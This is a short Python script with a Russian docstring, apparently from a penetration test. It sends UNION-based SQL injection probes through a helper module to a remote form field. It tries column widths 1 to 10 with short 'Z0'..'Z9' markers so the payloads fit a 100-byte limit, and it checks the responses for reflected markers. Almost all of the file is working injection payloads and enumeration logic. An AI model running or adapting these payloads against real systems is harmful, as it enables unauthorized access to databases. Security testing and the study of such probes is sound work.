"""Повторная проба UNION-проекции (F-14, канал B).

Первая серия не зашла: маркеры были длинными, и ширины 6+ не помещались
в лимит поля (100 Б). Здесь маркеры короткие ('Z0'..'Z9'), поэтому
проверяются все ширины сразу.

Плюс проверяется форма без 'AND 1=2' и вариант UNION (без ALL).

    python3 probe_union.py
"""
import re
import sys
import os

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from cporacle import payload_for, post_raw  # noqa: E402

FIO = 'Тест'


def attempt(label, cond):
    try:
        payload = payload_for(cond)
    except ValueError as exc:
        print('%-34s %s' % (label, exc))
        return None
    status, data = post_raw(payload, fio=FIO.encode('utf-8'))
    text = data.decode('utf-8', 'replace')
    marks = re.findall(r'"(Z\d)"', text)
    print('%-34s %4d Б  ok=%s  маркеры=%s'
          % (label, len(data), '//OK[' in text, marks[:6]))
    if marks:
        print('   тело:', text[:600])
    return text


def main():
    for width in range(1, 11):
        vals = ','.join("'Z%d'" % i for i in range(width))
        attempt('ширина %d, AND 1=2' % width,
                "'x'='x' AND 1=2 UNION ALL SELECT %s FROM DUAL" % vals)
    for width in (2, 3, 4, 6):
        vals = ','.join("'Z%d'" % i for i in range(width))
        attempt('ширина %d, UNION' % width,
                "'x'='x' UNION SELECT %s FROM DUAL" % vals)
    attempt('без 1=2, ширина 3',
            "1=1 UNION ALL SELECT 'Z0','Z1','Z2' FROM DUAL")
    attempt('подзапрос в UNION',
            "1=1 UNION ALL SELECT (SELECT 'Z0'),'Z1','Z2' FROM DUAL")


if __name__ == '__main__':
    main()
